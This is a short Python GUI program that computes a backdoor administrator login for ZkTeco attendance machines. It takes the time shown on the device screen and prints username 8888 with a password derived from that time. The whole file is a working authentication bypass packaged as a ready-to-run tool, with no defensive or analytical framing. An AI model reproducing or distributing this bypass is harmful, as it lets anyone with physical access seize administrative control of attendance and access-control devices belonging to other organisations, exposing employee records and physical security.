"""ZkTeco attendance machine: recover the admin password from the time shown on the device.

The device derives its reset code from its on-screen clock, so the code can be
computed offline: (9999 - shown_time) ** 2. The login is 8888 / that number.
Run: python3 main.py
"""

from tkinter import Button, Entry, Label, Tk


def reset_code(shown_time):
    """Password for the ZkTeco backdoor login 8888."""
    return (9999 - shown_time) ** 2


def build_app():
    root = Tk()
    root.title("ZkTeco Password Reset")
    root.config(bg="orange")

    def zkteco():
        raw = entry.get().strip()
        try:
            shown_time = int(raw)
        except ValueError:
            output.config(text="Enter a valid number")
            return
        output.config(text=f"Username: 8888\nPassword: {reset_code(shown_time)}")

    Label(root, text="Enter the time on the machine screen!",
          font=("calibri", 30, "bold"),
          background="orange",
          foreground="white").pack()

    entry = Entry(root, width=36)
    entry.pack()

    output = Label(root, text="",
                   font=("Arial", 15, "bold"),
                   background="black",
                   width=18,
                   foreground="white")
    output.pack(pady=20)

    Button(root, text="Calculate", background="green", width=20,
           foreground="black", command=zkteco).pack()
    Button(root, text="Exit", width=20, background="green",
           foreground="black", command=root.quit).pack()

    return root


if __name__ == "__main__":
    build_app().mainloop()
